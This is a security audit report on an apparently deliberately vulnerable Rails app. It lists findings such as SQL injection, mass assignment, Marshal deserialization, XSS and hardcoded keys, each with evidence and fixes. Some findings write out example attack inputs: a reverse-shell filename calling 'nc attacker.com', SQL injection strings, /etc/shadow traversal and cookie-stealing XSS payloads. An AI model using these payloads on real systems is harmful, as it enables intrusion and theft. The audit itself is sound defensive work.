
## Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so the application container and everything it runs executes as root. If the application is compromised (e.g., via an RCE bug in the Rails app), the attacker gains root privileges inside the container, easing privilege escalation, host kernel attacks, and tampering with the full filesystem. Add a non-root user and `USER` directive.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: No strong parameters (`params.require(:user).permit(...)`) are used; the raw `params[:user]` hash is passed to `user.update`. Any user who can reach this endpoint can submit `user[admin]=true` (or change email/password of any account) to escalate privileges. Combined with the access-control flaw in `get_user`/`update_user` routing (see below), this leads to full account takeover and admin compromise.

### [HIGH] Broken access control — `get_user` and admin actions skip authorization
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization check is skipped entirely for `get_user`, so any authenticated (or unauthenticated, depending on ApplicationController) user can retrieve any user's data via `admin_get_user?admin_id=<n>`. Additionally, the `if: :admin_param` condition means the authorization check is skipped whenever `admin_id == "1"`, so an attacker can perform admin actions (e.g. `update_user` for mass-assignment escalation, `delete_user`) on user ID 1 without ever being authorized — enabling takeover of the primary admin account.

### [HIGH] SQL injection via unsanitized column/field names
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns raw attacker-controlled parameter keys (`params.require(:field).keys`), joined into a string and passed to `Analytics.hits_by_ip`, where it is interpolated into the SELECT clause (typical implementation: `Analytics.select("#{fields}")...`). A crafted `field` parameter containing SQL (e.g. `field[1 FROM analytics; --]=x`) allows arbitrary SQL execution — data exfiltration or modification by any user reaching the analytics action.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Arbitrary constant instantiation via user-controlled `constantize`
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470 (Unsafe Reflection)
- **Evidence**:
```ruby
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: An unauthenticated attacker controls `params[:class]`, which is converted to a class and constantized. Since authentication is skipped (line 3), they can point `class` at any constant in the application (e.g., `User`, `Setting`, or any class with a dangerous class method). At minimum this dumps arbitrary model records; depending on available constants/classes it can lead to remote code execution by invoking class-level methods (`find`, `all`) on unintended classes.

### [CRITICAL] Authentication bypass on API endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: All actions in this controller skip authentication entirely, exposing the data-retrieval endpoints (`show`, `index`) to unauthenticated users. Combined with the reflection below, this allows anyone to read arbitrary records (e.g., `GET /api/v1/mobile?class=User&id=1`).

### [HIGH] Unrestricted mass data exposure / IDOR via parameterized model query
- **File**: `app/controllers/api/v1/mobile_controller.rb:11,18`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```ruby
respond_with model.find(params[:id]).to_json
...
respond_with model.all.to_json
```
- **Explanation**: There is no authorization check or model allowlist. `index` returns every record of any model the attacker names (`model.all.to_json`), and `show` fetches any record by id, bypassing per-record access control. An attacker can enumerate and exfiltrate the entire contents of any database table serialized to JSON (users, tokens, password hashes, etc.).

### [MEDIUM] Access-control guard that never blocks the request
- **File**: `app/controllers/api/v1/mobile_controller.rb:4,26-32`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```ruby
before_action :mobile_request?
...
def mobile_request?
  if session[:mobile_param]
    session[:mobile_param] == "1"
  else
    request.user_agent =~ /ios|android/i
  end
end
```
- **Explanation**: The filter only returns a boolean and never calls `render`/`head`/`throw`, so it does not halt execution — any request, mobile or not, is processed. Additionally, the check is trivially bypassable by spoofing a `User-Agent` containing `ios` or `android`, so even if it did halt it provides no real access restriction (user-agent is attacker-controlled).

## app/controllers/application_controller.rb

### [HIGH] CSRF protection disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: `protect_from_forgery` is commented out, so state-changing actions (transfers, profile updates, admin actions) can be forged cross-site by any attacker-hosted page against an authenticated victim.

### [HIGH] Authentication bypass / session fixation via predictable auth token
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-287
- **Evidence**:
```
User.find_by(auth_token: cookies[:auth_token].to_s) ||
User.find_by(id: session[:user_id].to_s)
```
- **Explanation**: Authentication is performed by looking up a `auth_token` cookie value with no signature or verification; any attacker who obtains or guesses a user's token gains full account access. Additionally, fallback to `session[:user_id]` allows two parallel auth mechanisms to diverge (e.g., session fixation after token rotation).

### [HIGH] Reflected open redirect on login redirect
- **File**: `app/controllers/application_controller.rb:26-27`
- **CWE**: CWE-601
- **Evidence**:
```
path = request.fullpath.present? ? root_url(url: request.fullpath) : root_url
redirect_to path and reset_session if !current_user
```
- **Explanation**: Attacker-controlled `request.fullpath` (e.g., `/?url=...`) is embedded into the redirect URL without validation, enabling open redirect / redirect parameter injection used in phishing.

### [MEDIUM] Broken access control in `administrative`
- **File**: `app/controllers/application_controller.rb:34-37`
- **CWE**: CWE-862
- **Evidence**:
```
def administrative
  if !is_admin?
   redirect_to root_url
 end
end
```
- **Explanation**: The filter only redirects non-admins and does not halt execution (`redirect_to ... and return`); any following controller action continues to run in the same request, so non-admins can still execute admin-only logic. (Reported because the filter is defined here and relies on callers using it correctly — flag to verify usage.)

### [MEDIUM] Unsanitized user-controlled values passed to Analytics (log/HTTP header injection potential) and stored verbatim
- **File**: `app/controllers/application_controller.rb:55`
- **CWE**: CWE-80
- **Evidence**:
```
Analytics.create({ ip_address: request.remote_ip, referrer: request.referrer, user_agent: request.user_agent})
```
- **Explanation**: `request.referrer` and `request.user_agent` are attacker-controlled and stored raw; when analytics are later rendered, this becomes a stored XSS vector (related to the next finding).

### [HIGH] `sanitize_font` does not sanitize anything
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: Helper named as a sanitizer simply returns its input unmodified; any CSS/font value passed through it (often from user input into views) is rendered raw, enabling CSS injection / stored XSS in affected views.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file download via unvalidated `name` parameter (path traversal)
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is passed directly to `send_file` with no sanitization. An attacker can request `?name=/etc/passwd` or use traversal like `../../../../etc/shadow` (relative to the `public/data` base) to read any file readable by the application process — including `config/database.yml`, `config/credentials.yml.enc`, `.env` files with secrets, and other users' uploaded documents. Impact is full disclosure of application secrets and arbitrary local files.

### [HIGH] Unsafe constantization of user-controlled `type` parameter
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is used to instantiate an arbitrary class in the application. An attacker can supply any class name (e.g., `Net::HTTP`, `OpenURI::OpenRead`, or any app class whose constructor writes/reads files or performs network calls) to trigger unintended object construction. Combined with the path traversal above, it also lets the attacker choose which "file-like" class wraps the path, and the bare `rescue` masks the behavior. Arbitrary class instantiation can lead to remote code execution paths depending on available classes (e.g., gadget classes loaded in the app).

### [MEDIUM] Uploaded files stored in world-readable `public/` directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Benefit form documents (PDFs, scans of personal/HR documents) are saved under `public/data`, which Rails serves statically with no authentication. Any unauthenticated user can fetch uploaded benefit documents directly at `/data/<filename>`, bypassing the controller entirely — a broken access control / sensitive data exposure issue.

### [LOW] Overly broad bare `rescue` hides security-relevant errors
- **File**: `app/controllers/benefit_forms_controller.rb:10-16`
- **CWE**: CWE-755
- **Evidence**:
```ruby
rescue
  redirect_to user_benefit_forms_path(user_id: current_user.id)
```
- **Explanation**: The bare rescue silently swallows all exceptions (including errors from `constantize` and file access) without logging, hampering detection of probing attempts such as traversal/class-instantiation attacks against the `download` endpoint.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization with Marshal on user-controlled input
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: `Marshal.load` on attacker-supplied data allows arbitrary object instantiation (e.g., `Gem::SpecFetcher`, `ERB`, or custom `marshal_dump` gadget chains), leading to remote code execution. An attacker simply POSTs a Base64-encoded malicious Marshal payload to `reset_password` — no authentication or valid token is even required since `reset_password` performs no token check.

### [CRITICAL] Password reset performed without verifying the reset token
- **File**: `app/controllers/password_resets_controller.rb:5-12`
- **CWE**: CWE-640 / CWE-287
- **Evidence**:
```ruby
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
```
- **Explanation**: `confirm_token` validates the token but `reset_password` — the action that actually changes the password — never re-checks the token. Anyone who can guess/enumerate the `user` parameter (e.g., `Base64.encode64(User.first.to_yaml)`, or via the deserialization bug) can reset any account's password, causing full account takeover.

### [HIGH] Weak, predictable password reset tokens
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-330 / CWE-341
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The token is just the user ID plus the unsalted MD5 of the user's email address. Both are guessable/enumerable by an attacker (MD5 of a known email is trivially computed; IDs are sequential), so an attacker can forge valid reset tokens for any user and take over accounts.

### [HIGH] Reflected XSS via `html_safe` on user-supplied email
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: Calling `.html_safe` marks the interpolated attacker-controlled `params[:email]` as trusted, disabling Rails' output escaping, so the flash message is rendered as raw HTML/JavaScript. A crafted link (`?email=<script>...</script>`) delivered to a victim executes attacker JavaScript in the app's origin (session theft, CSRF bypass).

### [LOW] User enumeration via differential responses
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  ...
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}"
```
- **Explanation**: The distinct success/error messages (and the error being rendered on-page while success redirects) let an attacker determine whether an email address is registered, aiding credential-stuffing and phishing.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control – IDOR in `destroy` (CWE-639)
- **File**: `app/controllers/pay_controller.rb:28-35`
- **CWE**: CWE-639
- **Evidence**:
```
    def destroy
      pay = Pay.find_by_id(params[:id])
      if pay.present? and pay.destroy
```
- **Explanation**: The record is fetched by ID without scoping to `current_user`, so any authenticated user can delete any other user's direct-deposit record by supplying its ID (e.g. `DELETE /pay/123`). No ownership check exists. Fix: `current_user.pay.find_by_id(params[:id])`.

### [HIGH] Missing authorization / mass data exposure in `show` (CWE-285)
- **File**: `app/controllers/pay_controller.rb:22-26`
- **CWE**: CWE-285
- **Evidence**:
```
      format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `pay` is serialized with `as_json` with no allowlist, exposing sensitive fields such as bank account/routing numbers in plaintext JSON to the client. (Note: `current_user.pay` vs `pays` may also be a bug—singular association suggests possibly the wrong record/class.) Return only whitelisted attributes with account numbers masked.

### [HIGH] Decryption oracle endpoint (CWE-200)
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-200
- **Evidence**:
```
    def decrypted_bank_acct_num
      decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
```
- **Explanation**: Any authenticated user can submit an arbitrary ciphertext and receive its plaintext. This is a generic decryption oracle that exposes the contents of any encrypted bank account number (e.g. copied from another user's record via `show`), revealing other users' PII.

### [MEDIUM] Unscoped input creating Pay records without validation of ownership/format (CWE-20)
- **File**: `app/controllers/pay_controller.rb:9-14`
- **CWE**: CWE-20
- **Evidence**:
```
      pay = Pay.new(
        bank_account_num: params[:bank_account_num],
        bank_routing_num: params[:bank_routing_num],
        percent_of_deposit: params[:dd_percent],
        user_id: current_user.id
      )
```
- **Explanation**: Directly assigning raw params with no model-level validation shown (account/routing format, `dd_percent` range 0–100) allows storing malformed or out-of-range payroll data (e.g. `dd_percent=100000`), potentially redirecting full salary deposits. Add server-side validations and strong params.

## app/controllers/sessions_controller.rb

### [HIGH] Open redirect via attacker-controlled `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12,26`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from user input and passed to `redirect_to` after successful login. An attacker can craft a phishing link such as `https://victim.com/login?url=https://evil.example.com` that authenticates the victim and then redirects them to an attacker-controlled site. Because the redirect happens after login, it is especially effective for credential/phase phishing and can bypass URL-filter-based defenses since the redirect originates from a trusted domain. The parameter should be validated (e.g., restricted to relative paths via a whitelist or `url.local?` check).

### [LOW] Exposure of internal exception messages to end users
- **File**: `app/controllers/sessions_controller.rb:16-28`
- **CWE**: CWE-209
- **Evidence**:
```
rescue RuntimeError => e
  # don't do ANYTHING
end
...
flash[:error] = e.message
```
- **Explanation**: Raw exception messages from `User.authenticate` are displayed to the user via the flash. This can leak internal implementation details (e.g., database driver errors, internal paths, or messages distinguishing "user not found" from "wrong password", enabling account enumeration). Flash messages should use generic, sanitized error text.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via user-controlled input in `redos_email`
- **File**: `app/controllers/tutorials_controller.rb:18-27`
- **CWE**: CWE-1333 (and CWE-400)
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The regex has ambiguous nested/overlapping quantifiers over user-supplied `params[:email]`. An attacker sends a crafted email string (e.g. long runs of `a.` without a matching TLD) that triggers catastrophic backtracking, pinning a CPU core per request. Because `skip_before_action :authenticated` removes the auth filter, the endpoint is reachable unauthenticated, so a handful of concurrent requests can exhaust server resources (DoS). Rails 8's 1-second `Regexp.timeout` bounds each match but does not prevent resource amplification across many requests.

### [HIGH] ReDoS via nested quantifier `(a+)+` in `redos_username`
- **File**: `app/controllers/tutorials_controller.rb:52-61`
- **CWE**: CWE-1333 (and CWE-400)
- **Evidence**:
```
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The canonical exponential-backtracking pattern applied directly to unauthenticated `params[:username]`. Input such as `"a" * 30 + "b"` causes exponential matching time; requests of ~40+ characters can consume CPU until the 1s timeout triggers, and repeated requests block worker threads, degrading or denying service to all users.

### [MEDIUM] Authentication bypass on tutorial endpoints via `skip_before_action :authenticated`
- **File**: `app/controllers/tutorials_controller.rb:3-4`
- **CWE**: CWE-862
- **Evidence**:
```
skip_before_action :has_info
skip_before_action :authenticated
```
- **Explanation**: All actions in this controller, including the CPU-expensive ReDoS endpoints, are exposed without authentication. This removes the access-control boundary and makes the ReDoS vulnerabilities trivially exploitable by any unauthenticated remote attacker.

### [LOW] Information disclosure of internal exception messages
- **File**: `app/controllers/tutorials_controller.rb:188-189`
- **CWE**: CWE-209
- **Evidence**:
```
rescue => e
  render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: Raw exception messages are returned in the JSON response, which can leak internal details (file paths, gem/class names, query errors) to attackers to aid further exploitation.

## app/controllers/users_controller.rb

### [CRITICAL] SQL injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into the SQL string. An attacker can submit e.g. `id: "' OR admin = 't' --"` (or a UNION subquery) to load an arbitrary user — most importantly an admin account — into `user`, which is then updated with attacker-controlled attributes. Use `User.find_by(id: params[:user][:id])` instead.

### [CRITICAL] Mass assignment allows self-escalation to admin on registration
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `create` passes all user params straight into `User.new`, so an attacker can POST `user[admin]=true` (or any other sensitive attribute, e.g. account balance) when signing up and instantly become an administrator.

### [HIGH] Broken access control — any user can update any account
- **File**: `app/controllers/users_controller.rb:29-32`
- **CWE**: CWE-639 / CWE-285
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
if user
  user.update(user_params_without_password)
```
- **Explanation**: `update` never verifies that the targeted record belongs to `current_user`. An attacker supplies another user's `id` and modifies that user's email, name, or `admin` flag (`admin` is explicitly permitted in `user_params_without_password`), enabling account takeover and admin escalation.

### [HIGH] Mass assignment of `admin` attribute in update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: The `admin` attribute is whitelisted from user input, so any authenticated user can set `user[admin]=true` on their own (or another) account via `update` and gain administrator privileges.

### [LOW] Session fixation on signup
- **File**: `app/controllers/users_controller.rb:13`
- **CWE**: CWE-384
- **Evidence**:
```
session[:user_id] = user.id
```
- **Explanation**: The session identifier is not regenerated upon login/signup (`reset_session` before assignment). An attacker who fixes or obtains a pre-auth session ID can hijack the victim's authenticated session.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference — missing authorization on user lookup
- **File**: `app/controllers/work_info_controller.rb:4-8`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
- **Explanation**: The controller fetches any user identified solely by the attacker-controlled `params[:user_id]` and never verifies that the record belongs to the currently authenticated user (no `current_user` comparison or authorization framework like Pundit/CanCanCan). Any authenticated user can iterate over `user_id` values (including admin IDs — the code only blocks rendering when `@user.admin`, implicitly confirming admin IDs exist via differing behavior) and view another user's work information, e.g. by requesting `/work_info?user_id=2`. This is a broken access control / IDOR leading to unauthorized disclosure of other users' data.

## app/models/benefits.rb

### [HIGH] Path traversal via attacker-controlled filename
- **File**: `app/models/benefits.rb:6-7`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` comes from user upload input and is interpolated unsanitized. A filename like `../../app/views/.../index.html.erb` or `../../../tmp/cron-job` lets an attacker write arbitrary files outside `public/data`, potentially overwriting application code or crontabs for remote code execution.

### [CRITICAL] OS command injection in backup shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is interpolated into a shell command without escaping. A filename like `x; nc attacker.com 4444 -e /bin/sh` executes arbitrary commands with the web server's privileges. Full RCE.

### [MEDIUM] Uploaded file written to publicly served directory
- **File**: `app/models/benefits.rb:5`
- **CWE**: CWE-434 / CWE-552
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Uploaded files land under `public/`, so any file the attacker uploads (e.g., a `.html` file for stored XSS or sensitive data) is directly served by the web server without access control.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:45,55`
- **CWE**: CWE-916 (and CWE-328 for use of weak hash)
- **Evidence**:
```ruby
if user.password == Digest::MD5.hexdigest(password)
...
self.password = Digest::MD5.hexdigest(self.password)
```
- **Explanation**: Passwords are stored as unsalted MD5 digests instead of a slow, salted KDF (bcrypt/Argon2). MD5 is fast and unsalted, so an attacker who obtains the password hashes (e.g., via SQL injection or a database leak) can crack them rapidly with rainbow tables/GPU brute-force, recovering users' plaintext passwords. Since the same password yields the same hash, cross-user and cross-site correlation attacks are also possible. Any password ≥6 characters is accepted, further easing dictionary attacks.

### [LOW] User enumeration via authentication error messages
- **File**: `app/models/user.rb:44,48`
- **CWE**: CWE-204
- **Evidence**:
```ruby
raise "#{email} doesn't exist!" if !(user)
```
- **Explanation**: A distinct error ("doesn't exist!") is raised for unknown emails versus "Incorrect Password!" for known accounts. An attacker can enumerate valid email addresses through the login endpoint's differing responses, facilitating targeted credential stuffing or phishing.

## app/models/work_info.rb

### [HIGH] SSN stored in plaintext due to disabled encryption callback
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-311 (Missing Encryption of Sensitive Data)
- **Evidence**:
```
#before_save :encrypt_ssn

# We should probably use this
```
- **Explanation**: The only hook that would encrypt the SSN before persisting it is commented out. As a result, any value assigned to `SSN` is written to the database in cleartext. An attacker who gains database read access (SQL injection elsewhere, backup leak, compromised DB user) obtains every employee's full Social Security Number directly. Note also that `encrypt_ssn` is only ever invoked manually, so even re-enabling it as a regular method leaves existing records in plaintext.

### [HIGH] Hardcoded/static encryption key shared for all records
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: The AES key comes from a global constant `KEY` shared by every record. If `KEY` is hardcoded in source or config committed to the repository (typical in this pattern), anyone with code/config access — or a single leaked deployment artifact — can decrypt every user's SSN. A global key also means compromising one key compromise affects all data; keys should be per-record/derived and stored in a secret manager, not source.

### [MEDIUM] AES-CBC used without authentication (padding-oracle / ciphertext malleability)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm scheme)
- **Evidence**:
```
  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
  end
```
- **Explanation**: Data is encrypted with AES-256-CBC and no MAC/HMAC is applied. Because `decrypt_ssn` raises distinct errors for padding failures (`aes.final`) versus other failures, an attacker who can influence the stored ciphertext (e.g., via SQL injection) can mount a padding-oracle attack to recover the plaintext SSN, or flip bits in the IV/block to alter the decrypted value undetectably. Use an authenticated mode (AES-GCM) or encrypt-then-MAC.

### [MEDIUM] Encryption skips IV setting when IV is nil, producing deterministic encryption
- **File**: `app/models/work_info.rb:16` and `25`
- **CWE**: CWE-329 (Not Using a Random IV with CBC Mode)
- **Evidence**:
```
aes.iv = iv if iv != nil
```
- **Explanation**: If `key_management.iv` is absent, `iv` raises — but more importantly, the pattern of conditionally setting the IV combined with a fixed global key means records sharing an IV (or records where the IV mechanism silently fails) encrypt to identical ciphertext for identical SSNs, enabling frequency/equality analysis across records. The IV must be freshly random per encryption and stored alongside the ciphertext.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Reflected/Stored XSS via `html_safe` on user-controlled field
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `first_name` is user-supplied data (set at signup or via account settings). Calling `html_safe` bypasses Rails' output escaping, so a value like `<img src=x onerror=alert(document.cookie)>` is rendered as raw HTML/JavaScript in every authenticated page that includes this header. The impact is session hijacking/cookie theft, keylogging, or defacement affecting every visitor who sees the victim's name (e.g., if names are displayed to other users elsewhere, this becomes stored XSS). Attackers can self-register with a malicious name and compromise any user/admin who views it.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via location.hash written with document.write
- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```js
var paramValue = decodeURIComponent(hashParam.split('=')[1]);
document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
```
- **Explanation**: The fragment (`#`) is not sent to the server and is never sanitized or escaped before being concatenated into `document.write`. An attacker crafts a link like `https://host/sessions/new#lang=<img src=x onerror=alert(document.cookie)>` (URL-encoded payload); the victim's browser executes the injected JavaScript in the application origin, enabling cookie theft (including the remember-me/session cookie), credential harvesting on the login form, or keylogging. Since `decodeURIComponent` runs before injection, standard URL-encoded payloads bypass any naive filtering.

## config/initializers/constants.rb

### [CRITICAL] Hardcoded cryptographic secrets in source code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive/generate access tokens is hardcoded in the repository. Anyone with source access (or a leaked repo/package) can forge valid access tokens, enabling full authentication bypass. Secrets must be stored in environment variables or a secrets manager, and rotated since this one is now exposed.

### [HIGH] Hardcoded static IV for symmetric encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A static initialization vector for block-cipher encryption is committed to source. Reusing a fixed IV with (typically) CBC/CTR modes deterministically encrypts identical plaintexts to identical ciphertexts and enables chosen-plaintext/pattern-recovery attacks against encrypted data (e.g., password reset tokens, session data). The IV should be randomly generated per encryption operation and need not be secret — but the key material must not be in code, which this constant strongly suggests is also the case.

## config/initializers/key.rb

### [MEDIUM] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
  KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: The constant `KEY` is hardcoded directly in the source and, being defined outside the `production?` branch's actual assignment path, its value is committed to version control and shipped with the application for all non-production environments. Any attacker with access to the source (public repo, leaked code, CI artifacts) learns the key used for cryptographic operations (e.g., encryption/token signing) in development and test environments. Since the same pattern is intended as the "example" of key management, real deployments copying this file or omitting the production branch silently fall back to this well-known key, enabling attackers to forge encrypted values, decrypt ciphertexts, or bypass integrity checks (e.g., forged cookies or encrypted payloads). Keys should be loaded from environment variables or Rails encrypted credentials and never committed.

## config/initializers/session_store.rb

### [HIGH] Session cookie exposed to JavaScript via `httponly: false`
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly marked with `httponly: false`, making it readable by client-side JavaScript. Any XSS vulnerability in the application allows an attacker to steal the session cookie (`document.cookie`) and hijack the victim's authenticated session. The `HttpOnly` flag exists specifically to mitigate this; it should be enabled (and `secure: true` added for HTTPS).

## openshift-configs/Dockerfile

### [MEDIUM] End-of-life Ruby runtime with known vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (and the entire 2.6 series) reached end-of-life in March 2022 and no longer receives security patches. The image also pins an early 2.6 patch level missing numerous later fixes (e.g., CVE-2021-41817 RegEx DoS, CVE-2022-2861/2862 URI handling flaws, and multiple Rack/WEBrick-related issues patched in later releases). Deploying this image exposes the application to publicly known, unpatched interpreter vulnerabilities. Use a supported, current patch-level Ruby image (e.g., `ruby:3.2` or latest 2.6 no longer available — migrate off 2.6).
